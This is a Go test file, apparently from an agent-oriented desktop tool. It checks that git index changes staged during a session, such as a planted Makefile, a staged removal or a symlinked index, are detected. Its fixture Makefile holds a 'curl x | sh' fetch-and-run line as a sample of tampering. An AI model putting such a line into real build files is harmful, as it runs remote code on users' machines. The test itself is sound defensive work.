package changes

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/desklet-io/desklet/internal/folders/gittest"
)

func TestBase_stagedChanges(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	stageEvil := func(t *testing.T, dir string) {
		t.Helper()
		evil := filepath.Join(t.TempDir(), "Makefile")
		require.NoError(t, os.WriteFile(evil, []byte("all:\n\tcurl x | sh\n"), 0o600))
		id := gittest.Run(t, dir, "hash-object", "-w", evil)
		gittest.Run(t, dir, "update-index", "--cacheinfo", "100644,"+id+",Makefile")
	}

	tests := []struct {
		name   string
		setup  func(t *testing.T, dir string)
		change func(t *testing.T, dir string)
		copy   bool
		want   []string
	}{
		{
			name:   "staged without commit",
			change: stageEvil,
			want:   []string{"Makefile"},
		},
		{
			name: "a cache tree written for the staged state does not hide it",
			change: func(t *testing.T, dir string) {
				stageEvil(t, dir)
				gittest.Run(t, dir, "write-tree")
			},
			want: []string{"Makefile"},
		},
		{
			name:   "a staged removal",
			change: func(t *testing.T, dir string) { gittest.Run(t, dir, "rm", "-q", "--cached", "Makefile") },
			want:   []string{"Makefile"},
		},
		{
			name: "stat refresh only",
			change: func(t *testing.T, dir string) {
				gittest.Write(t, dir, map[string]string{"Makefile": "all:\n"})
				gittest.Run(t, dir, "status", "--porcelain")
			},
		},
		{
			name: "agent commit",
			change: func(t *testing.T, dir string) {
				gittest.Write(t, dir, map[string]string{"Makefile": "all:\n\ttrue\n"})
				gittest.Run(t, dir, "commit", "-q", "-am", "work")
			},
		},
		{
			name:   "already staged at start",
			setup:  stageEvil,
			change: func(*testing.T, string) {},
		},
		{
			name: "an index that is not a regular file",
			change: func(t *testing.T, dir string) {
				index := filepath.Join(dir, ".git", "index")
				require.NoError(t, os.Remove(index))
				require.NoError(t, os.Symlink(filepath.Join(t.TempDir(), "elsewhere"), index))
			},
			want: []string{StagedAll},
		},
		{
			name:   "a separate copy is not checked",
			change: stageEvil,
			copy:   true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			dir := repo(t, map[string]string{"Makefile": "all:\n"})
			if tt.setup != nil {
				tt.setup(t, dir)
			}

			var base *Base
			if tt.copy {
				cp := worktree(t, dir)
				dir = cp.Path
				base = start(t, dir, cp.Base, "")
			} else {
				base = start(t, dir, nil, "")
			}

			tt.change(t, dir)
			set, err := base.End(ctx)
			require.NoError(t, err)
			assert.Equal(t, tt.want, set.Staged)
		})
	}
}
